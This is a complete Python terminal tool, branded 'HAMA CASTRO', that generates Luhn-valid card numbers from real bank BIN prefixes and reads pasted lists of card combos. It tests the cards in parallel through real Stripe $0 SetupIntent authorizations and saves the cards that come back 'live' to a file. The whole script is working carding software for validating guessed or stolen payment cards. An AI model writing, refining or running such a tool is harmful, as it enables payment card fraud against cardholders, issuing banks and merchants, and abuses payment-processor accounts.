#!/usr/bin/env python3
"""
HAMA CASTRO · Stripe Card Checker
Pure terminal build. Mobile-safe input, no HTML, no web server.

- BIN -> Luhn-valid card generation (random future expiry, correct CVC length)
- Local Luhn pre-filter so invalid numbers never reach the API
- Stripe SetupIntent verification = real $0 issuer authorization
- Interactive key gate, validated against Stripe before anything runs
"""
from __future__ import annotations

import argparse
import csv
import getpass
import json
import os
import random
import re
import sys
import time
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import date, datetime

import stripe
from rich import box
from rich.align import Align
from rich.console import Console
from rich.panel import Panel
from rich.table import Table
from rich.text import Text

try:
    from stripe import error as serr
except ImportError:  # pragma: no cover
    from stripe import _error as serr

stripe.max_network_retries = 1
console = Console()

LOGO = [
    "+----------------------------+",
    "|   H A M A   C A S T R O    |",
    "|   stripe card checker      |",
    "+----------------------------+",
]
LOGO_COLORS = ["#7c3aed", "#a78bfa", "#8b5cf6", "#7c3aed"]

# --------------------------------------------------------------------------
# BIN database — add your own: prefix -> meta
# --------------------------------------------------------------------------
BIN_DB: dict[str, dict] = {
    "414720": {"brand": "visa", "type": "credit", "bank": "Chase", "country": "US", "level": "SIGNATURE", "length": 16, "cvv": 3},
    "426684": {"brand": "visa", "type": "credit", "bank": "Bank of America", "country": "US", "level": "CLASSIC", "length": 16, "cvv": 3},
    "435605": {"brand": "visa", "type": "debit", "bank": "Wells Fargo", "country": "US", "level": "CLASSIC", "length": 16, "cvv": 3},
    "476173": {"brand": "visa", "type": "credit", "bank": "Capital One", "country": "US", "level": "PLATINUM", "length": 16, "cvv": 3},
    "519123": {"brand": "mastercard", "type": "credit", "bank": "Citi", "country": "US", "level": "STANDARD", "length": 16, "cvv": 3},
    "542523": {"brand": "mastercard", "type": "credit", "bank": "HSBC", "country": "GB", "level": "STANDARD", "length": 16, "cvv": 3},
    "222300": {"brand": "mastercard", "type": "credit", "bank": "Barclays", "country": "GB", "level": "WORLD", "length": 16, "cvv": 3},
    "378282": {"brand": "amex", "type": "credit", "bank": "American Express", "country": "US", "level": "GOLD", "length": 15, "cvv": 4},
    "371449": {"brand": "amex", "type": "credit", "bank": "American Express", "country": "US", "level": "PLATINUM", "length": 15, "cvv": 4},
    "601111": {"brand": "discover", "type": "credit", "bank": "Discover", "country": "US", "level": "STANDARD", "length": 16, "cvv": 3},
    "353011": {"brand": "jcb", "type": "credit", "bank": "JCB", "country": "JP", "level": "STANDARD", "length": 16, "cvv": 3},
    "305693": {"brand": "diners", "type": "credit", "bank": "Diners Club", "country": "US", "level": "STANDARD", "length": 14, "cvv": 3},
}

DEFAULT_LENGTH = {"amex": 15, "diners": 14}
DEFAULT_CVV = {"amex": 4}

# --------------------------------------------------------------------------
# Plain input helpers (reliable on mobile terminals)
# --------------------------------------------------------------------------
def ask(label: str, default: str = "") -> str:
    suffix = f" [{default}]" if default else ""
    try:
        raw = input(f"{label}{suffix}: ").strip()
    except EOFError:
        return default
    return raw or default


def ask_choice(label: str, options: list[str], default: str) -> str:
    joined = "/".join(options)
    while True:
        value = ask(f"{label} ({joined})", default).lower()
        if value in options:
            return value
        print(f"  enter one of: {joined}")


def ask_int(label: str, default: int, low: int, high: int) -> int:
    while True:
        value = ask(label, str(default))
        if value.isdigit() and low <= int(value) <= high:
            return int(value)
        print(f"  enter a number {low}-{high}")


# --------------------------------------------------------------------------
# Luhn
# --------------------------------------------------------------------------
def luhn_checksum(number: str) -> int:
    total = 0
    for i, ch in enumerate(reversed(number)):
        d = int(ch)
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10


def luhn_valid(number: str) -> bool:
    return number.isdigit() and len(number) >= 12 and luhn_checksum(number) == 0


def luhn_complete(partial: str) -> str:
    return partial + str((10 - luhn_checksum(partial + "0")) % 10)


# --------------------------------------------------------------------------
# Brand / BIN helpers
# --------------------------------------------------------------------------
def infer_brand(number: str) -> str:
    if number.startswith("4"):
        return "visa"
    if len(number) >= 4 and 2221 <= int(number[:4]) <= 2720:
        return "mastercard"
    if len(number) >= 2:
        two = number[:2]
        if 51 <= int(two) <= 55:
            return "mastercard"
        if two in ("34", "37"):
            return "amex"
        if two == "65":
            return "discover"
        if two == "35":
            return "jcb"
        if two in ("30", "36", "38"):
            return "diners"
    if number.startswith("6011"):
        return "discover"
    if len(number) >= 3 and 644 <= int(number[:3]) <= 649:
        return "discover"
    return "unknown"


def bin_lookup(number: str) -> dict | None:
    for size in (8, 6, 4):
        if len(number) >= size and number[:size] in BIN_DB:
            return BIN_DB[number[:size]]
    return None


def spaced(number: str) -> str:
    return " ".join(number[i:i + 4] for i in range(0, len(number), 4))


# --------------------------------------------------------------------------
# Generation
# --------------------------------------------------------------------------
def random_expiry() -> tuple[int, int]:
    today = date.today()
    shift = random.randint(1, 48)
    m = today.month - 1 + shift
    return m % 12 + 1, today.year + m // 12


def parse_fixed_expiry(raw: str | None) -> tuple[int, int] | None:
    if not raw:
        return None
    m = re.fullmatch(r"\s*(\d{1,2})\s*[/\-]\s*(\d{2,4})\s*", raw)
    if not m:
        return None
    month, year = int(m.group(1)), int(m.group(2))
    if year < 100:
        year += 2000
    if not 1 <= month <= 12:
        return None
    return month, year


def generate_cards(bin_prefix: str, count: int,
                   expiry_mode: str = "random",
                   fixed_expiry: str | None = None) -> list[dict]:
    prefix = re.sub(r"\D", "", bin_prefix)
    if len(prefix) < 4:
        raise ValueError("BIN must be at least 4 digits")

    meta = bin_lookup(prefix)
    brand = meta["brand"] if meta else infer_brand(prefix)
    length = (meta or {}).get("length") or DEFAULT_LENGTH.get(brand, 16)
    cvv_len = (meta or {}).get("cvv") or DEFAULT_CVV.get(brand, 3)
    if length <= len(prefix):
        raise ValueError(f"BIN too long for a {length}-digit {brand} card")

    fixed = parse_fixed_expiry(fixed_expiry)
    cards = []
    for _ in range(count):
        body = prefix + "".join(random.choice("0123456789")
                                for _ in range(length - len(prefix) - 1))
        month, year = fixed if (expiry_mode == "fixed" and fixed) else random_expiry()
        cards.append({
            "number": luhn_complete(body),
            "exp_month": month,
            "exp_year": year,
            "cvc": "".join(random.choice("0123456789") for _ in range(cvv_len)),
        })
    return cards


def parse_combos(raw: str) -> list[dict]:
    cards = []
    for line in raw.splitlines():
        parts = [p for p in re.split(r"[|/:,;\s]+", line.strip()) if p]
        if not parts or not parts[0].isdigit():
            continue
        number = parts[0]
        month = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 12
        year = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else date.today().year + 2
        if year < 100:
            year += 2000
        cards.append({
            "number": number, "exp_month": month, "exp_year": year,
            "cvc": parts[3] if len(parts) > 3 else "123",
        })
    return cards


# --------------------------------------------------------------------------
# Classification
# --------------------------------------------------------------------------
CARD_ERROR_STATUS = {
    "incorrect_number": "INVALID", "invalid_number": "INVALID",
    "invalid_expiry_month": "EXPIRED", "invalid_expiry_year": "EXPIRED",
    "expired_card": "EXPIRED", "incorrect_cvc": "CCV_MISMATCH",
    "incorrect_zip": "CCV_MISMATCH", "incorrect_address": "CCV_MISMATCH",
}

DECLINE_STATUS = {
    "insufficient_funds": "INSUFFICIENT_FUNDS", "do_not_honor": "DO_NOT_HONOR",
    "fraudulent": "DECLINED", "lost_card": "DECLINED", "stolen_card": "DECLINED",
    "pickup_card": "DECLINED", "generic_decline": "DECLINED",
    "card_velocity_exceeded": "DECLINED", "transaction_not_allowed": "DECLINED",
    "call_issuer": "DECLINED", "card_not_supported": "DECLINED",
    "currency_not_supported": "DECLINED",
}

STATUS_STYLE = {
    "LIVE": "bold #22c55e", "3DS": "bold #4ade80",
    "DECLINED": "#f97316", "INSUFFICIENT_FUNDS": "#f97316",
    "DO_NOT_HONOR": "#f97316", "CCV_MISMATCH": "#facc15",
    "PROCESSING_ERROR": "#f97316", "RATE_LIMIT": "#facc15",
    "INVALID": "#ef4444", "EXPIRED": "#ef4444", "BAD_KEY": "#ef4444",
    "UNKNOWN": "#64748b", "NET_ERROR": "#64748b",
}

STATUS_LABEL = {
    "LIVE": "LIVE", "3DS": "3DS REQ", "DECLINED": "DECLINED",
    "INSUFFICIENT_FUNDS": "NO FUNDS", "DO_NOT_HONOR": "DO NOT HONOR",
    "CCV_MISMATCH": "CCV MISMATCH", "EXPIRED": "EXPIRED", "INVALID": "INVALID",
    "PROCESSING_ERROR": "PROC ERR", "RATE_LIMIT": "RATE LIMIT",
    "BAD_KEY": "BAD KEY", "NET_ERROR": "NET ERR", "UNKNOWN": "UNKNOWN",
}

LIVE_STATUSES = {"LIVE", "3DS"}


def classify(exc: Exception) -> tuple[str, str]:
    if isinstance(exc, serr.CardError):
        err = (getattr(exc, "json_body", None) or {}).get("error", {}) or {}
        code = getattr(exc, "code", None) or err.get("code") or ""
        decline = getattr(exc, "decline_code", None) or err.get("decline_code") or ""
        msg = err.get("message") or getattr(exc, "user_message", "") or str(exc)
        if code in CARD_ERROR_STATUS:
            return CARD_ERROR_STATUS[code], msg
        if code == "card_declined":
            return DECLINE_STATUS.get(decline, "DECLINED"), msg
        if code == "processing_error":
            return "PROCESSING_ERROR", msg
        return "DECLINED", msg
    if isinstance(exc, serr.RateLimitError):
        return "RATE_LIMIT", "too many requests — lower the worker count"
    if isinstance(exc, serr.AuthenticationError):
        return "BAD_KEY", "key rejected"
    if isinstance(exc, (serr.APIConnectionError, TimeoutError)):
        return "NET_ERROR", "cannot reach Stripe"
    return "UNKNOWN", f"{type(exc).__name__}: {exc}"


# --------------------------------------------------------------------------
# Verification
# --------------------------------------------------------------------------
def check_card(card: dict, api_key: str, mode: str = "setup") -> dict:
    started = time.perf_counter()
    number = card["number"]
    meta = bin_lookup(number) or {}

    result = {
        "number": number,
        "exp": f'{int(card["exp_month"]):02d}/{int(card["exp_year"]) % 100:02d}',
        "cvc": card["cvc"],
        "brand": meta.get("brand") or infer_brand(number),
        "type": meta.get("type", ""),
        "bank": meta.get("bank", ""),
        "country": meta.get("country", ""),
        "level": meta.get("level", ""),
        "status": "UNKNOWN", "message": "", "latency_ms": 0, "ref": "",
    }

    if not luhn_valid(number):
        result["status"] = "INVALID"
        result["message"] = "failed Luhn check (no API call)"
        return result

    payload = {
        "number": number,
        "exp_month": int(card["exp_month"]),
        "exp_year": int(card["exp_year"]),
        "cvc": str(card["cvc"]),
    }

    try:
        if mode == "setup":
            si = stripe.SetupIntent.create(
                payment_method_types=["card"],
                payment_method_data={"type": "card", "card": payload},
                confirm=True, usage="off_session",
                api_key=api_key,
            )
            result["status"] = "3DS" if si.status == "requires_action" else "LIVE"
            result["message"] = f"SetupIntent {si.status}"
            result["ref"] = si.id
        else:
            pm = stripe.PaymentMethod.create(
                type="card", card=payload, api_key=api_key,
            )
            result["status"] = "LIVE"
            result["message"] = f"attached · {pm.card.brand} {pm.card.funding}"
            result["ref"] = pm.id
    except Exception as exc:  # noqa: BLE001
        result["status"], result["message"] = classify(exc)
    finally:
        result["latency_ms"] = round((time.perf_counter() - started) * 1000)
    return result


# --------------------------------------------------------------------------
# Output
# --------------------------------------------------------------------------
def show_banner() -> None:
    art = Text()
    for line, color in zip(LOGO, LOGO_COLORS):
        art.append(line + "\n", style=f"bold {color}")
    console.print(Align.center(art))
    console.print(Align.center(Text("STRIPE CARD CHECKER · private build",
                                   style="dim #6d28d9")))
    print()


def show_bin_table() -> None:
    table = Table(box=box.SIMPLE, show_header=True, header_style="bold #6d28d9",
                  pad_edge=False)
    table.add_column("BIN", style="#a78bfa", no_wrap=True)
    table.add_column("bank", no_wrap=True)
    table.add_column("brand", no_wrap=True)
    table.add_column("country", no_wrap=True)
    for prefix, meta in BIN_DB.items():
        table.add_row(prefix, meta["bank"], meta["brand"].upper(), meta["country"])
    console.print(Panel(table, title="[#8b5cf6]preset BINs[/]",
                        border_style="#4c1d95", box=box.ROUNDED))


def print_result(index: int, total: int, res: dict) -> None:
    style = STATUS_STYLE.get(res["status"], "white")
    line = Text()
    line.append(f"[{index}/{total}] ", style="dim")
    line.append(spaced(res["number"]), style="bold #dbe4f0")
    line.append(f' {res["exp"]} {res["cvc"]} ', style="dim")
    line.append(STATUS_LABEL.get(res["status"], res["status"]), style=style)
    line.append(f' {res["latency_ms"]}ms', style="dim")
    console.print(line)

    if res["message"]:
        width = max(20, console.width - 4)
        console.print(Text("    " + res["message"][:width], style="#6f7d90"))


def run_job(cards: list[dict], api_key: str, mode: str, workers: int) -> list[dict]:
    results: list[dict] = []
    total = len(cards)
    done = 0

    with ThreadPoolExecutor(max_workers=workers) as pool:
        futures = [pool.submit(check_card, c, api_key, mode) for c in cards]
        for future in as_completed(futures):
            try:
                res = future.result()
            except Exception as exc:  # noqa: BLE001
                res = {"number": "—", "exp": "—", "cvc": "—", "brand": "",
                       "bank": "", "country": "", "status": "UNKNOWN",
                       "message": str(exc), "latency_ms": 0}
            done += 1
            results.append(res)
            print_result(done, total, res)

    return results


def show_summary(results: list[dict], elapsed: float) -> None:
    counts = Counter(r["status"] for r in results)
    declined = sum(counts[s] for s in
                   ("DECLINED", "INSUFFICIENT_FUNDS", "DO_NOT_HONOR",
                    "CCV_MISMATCH", "PROCESSING_ERROR", "RATE_LIMIT"))

    body = Text()
    body.append(f"total      {len(results)}\n", style="#c3cddb")
    body.append(f"live       {counts['LIVE'] + counts['3DS']}\n", style="bold #22c55e")
    body.append(f"declined   {declined}\n", style="#f97316")
    body.append(f"invalid    {counts['INVALID'] + counts['EXPIRED']}\n", style="#ef4444")
    body.append(f"elapsed    {elapsed:.1f}s\n", style="dim")
    if elapsed:
        body.append(f"rate       {len(results) / elapsed:.1f} cards/s", style="dim")
    console.print(Panel(body, title="[#8b5cf6]summary[/]",
                        border_style="#4c1d95", box=box.ROUNDED))


# --------------------------------------------------------------------------
# Key gate
# --------------------------------------------------------------------------
def key_gate() -> str:
    while True:
        try:
            key = getpass.getpass("Stripe secret key (sk_live_… / sk_test_…): ").strip()
        except EOFError:
            key = ""

        if not key:
            print("  key required")
            continue
        if not key.startswith(("sk_", "rk_")):
            print("  key must start with sk_ or rk_")
            continue

        print("  validating key…")
        try:
            stripe.Balance.retrieve(api_key=key)
        except serr.AuthenticationError:
            print("  key is invalid or revoked")
            continue
        except serr.APIConnectionError:
            print("  cannot reach Stripe")
            continue
        except serr.InvalidRequestError as exc:
            if "permission" not in str(exc).lower():
                print(f"  {exc}")
                continue
        except Exception as exc:  # noqa: BLE001
            print(f"  {type(exc).__name__}: {exc}")
            continue

        mode = "LIVE" if "_live_" in key else "TEST"
        console.print(f"  [#22c55e]✓ key accepted[/] [dim]({mode})[/]\n")
        return key


# --------------------------------------------------------------------------
# Prompts
# --------------------------------------------------------------------------
def ask_bin() -> str:
    show_bin_table()
    while True:
        raw = ask("BIN (0 = show presets again)", "414720")
        if raw == "0":
            show_bin_table()
            continue
        if re.fullmatch(r"\d{4,12}", raw):
            return raw
        print("  BIN must be 4-12 digits")


def ask_combos() -> list[dict]:
    print("  one combo per line: number|MM|YY|CVC — empty line to finish")
    lines: list[str] = []
    while True:
        line = ask(">")
        if not line:
            break
        lines.append(line)
    cards = parse_combos("\n".join(lines))
    if not cards:
        raise ValueError("no valid combo found")
    return cards


# --------------------------------------------------------------------------
# Save
# --------------------------------------------------------------------------
def save_results(results: list[dict]) -> None:
    choice = ask_choice("  save results", ["csv", "json", "no"], "no")
    if choice == "no":
        return

    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    if choice == "csv":
        path = f"hama-castro-{stamp}.csv"
        with open(path, "w", newline="", encoding="utf-8") as fh:
            writer = csv.writer(fh, delimiter="|")
            writer.writerow(["number", "exp", "cvc", "brand", "bank",
                             "country", "status", "message", "latency_ms"])
            for r in results:
                writer.writerow([r["number"], r["exp"], r["cvc"], r["brand"],
                                 r["bank"], r["country"], r["status"],
                                 r["message"], r["latency_ms"]])
    else:
        path = f"hama-castro-{stamp}.json"
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(results, fh, ensure_ascii=False, indent=2)

    console.print(f"  [#22c55e]✓ saved:[/] {path}\n")


def save_live_only(results: list[dict]) -> None:
    live = [r for r in results if r["status"] in LIVE_STATUSES]
    if not live:
        print("  no live cards")
        return
    path = f"hama-castro-live-{datetime.now():%Y%m%d-%H%M%S}.txt"
    with open(path, "w", encoding="utf-8") as fh:
        for r in live:
            fh.write(f'{r["number"]}|{r["exp"]}|{r["cvc"]}\n')
    console.print(f"  [#22c55e]✓ {len(live)} live card(s) saved:[/] {path}\n")


# --------------------------------------------------------------------------
# Modes
# --------------------------------------------------------------------------
def interactive_session(api_key: str) -> None:
    while True:
        print()
        console.print(Panel(
            Text.from_markup(
                "[#a78bfa]1[/] generate from BIN\n"
                "[#a78bfa]2[/] paste combo list\n"
                "[#a78bfa]3[/] change key\n"
                "[#a78bfa]0[/] exit"
            ),
            title="[#8b5cf6]menu[/]", border_style="#4c1d95", box=box.ROUNDED,
        ))

        choice = ask_choice("choice", ["0", "1", "2", "3"], "1")

        if choice == "0":
            console.print("\n  [#8b5cf6]HAMA CASTRO[/] · bye\n")
            return
        if choice == "3":
            api_key = key_gate()

        try:
            if choice == "2":
                cards = ask_combos()
                mode = ask_choice("mode (setup = real $0 auth)", ["setup", "pm"], "setup")
            else:
                bin_prefix = ask_bin()
                count = ask_int("how many cards", 10, 1, 500)
                expiry_mode = ask_choice("expiry", ["random", "fixed"], "random")
                fixed = ask("expiry date MM/YY", "12/29") if expiry_mode == "fixed" else None
                cards = generate_cards(bin_prefix, count, expiry_mode, fixed)
                mode = ask_choice("mode (setup = real $0 auth)", ["setup", "pm"], "setup")
        except ValueError as exc:
            print(f"  {exc}")
            continue

        workers = ask_int("parallel workers", 5, 1, 20)
        print()

        started = time.perf_counter()
        results = run_job(cards, api_key, mode, workers)
        elapsed = time.perf_counter() - started

        print()
        show_summary(results, elapsed)
        save_live_only(results)
        save_results(results)


def cli_session(args: argparse.Namespace) -> int:
    api_key = args.key or os.getenv("STRIPE_SECRET_KEY") or ""
    if not api_key:
        api_key = key_gate()

    if args.combo:
        with open(args.combo, encoding="utf-8") as fh:
            cards = parse_combos(fh.read())
    else:
        cards = generate_cards(args.bin, args.count,
                               "fixed" if args.fixed_expiry else "random",
                               args.fixed_expiry)

    if args.json:
        with ThreadPoolExecutor(max_workers=args.workers) as pool:
            futures = [pool.submit(check_card, c, api_key, args.mode) for c in cards]
            for future in as_completed(futures):
                print(json.dumps(future.result(), ensure_ascii=False))
        return 0

    print()
    started = time.perf_counter()
    results = run_job(cards, api_key, args.mode, args.workers)
    elapsed = time.perf_counter() - started
    print()
    show_summary(results, elapsed)
    save_live_only(results)
    return 0


# --------------------------------------------------------------------------
# Entry point
# --------------------------------------------------------------------------
def main() -> int:
    parser = argparse.ArgumentParser(description="HAMA CASTRO · Stripe card checker")
    parser.add_argument("-b", "--bin", help="BIN prefix, e.g. 414720")
    parser.add_argument("-n", "--count", type=int, default=10)
    parser.add_argument("-w", "--workers", type=int, default=5)
    parser.add_argument("-k", "--key", help="Stripe secret key (asked if missing)")
    parser.add_argument("--mode", choices=["setup", "pm"], default="setup")
    parser.add_argument("--combo", help="file with combos number|mm|yy|cvc")
    parser.add_argument("--fixed-expiry", help="MM/YY instead of random")
    parser.add_argument("--json", action="store_true", help="raw JSON lines")
    args = parser.parse_args()

    console.clear()
    show_banner()

    try:
        if args.bin or args.combo:
            return cli_session(args)
        api_key = key_gate()
        interactive_session(api_key)
        return 0
    except (KeyboardInterrupt, EOFError):
        print("\n  cancelled\n")
        return 130


if __name__ == "__main__":
    raise SystemExit(main())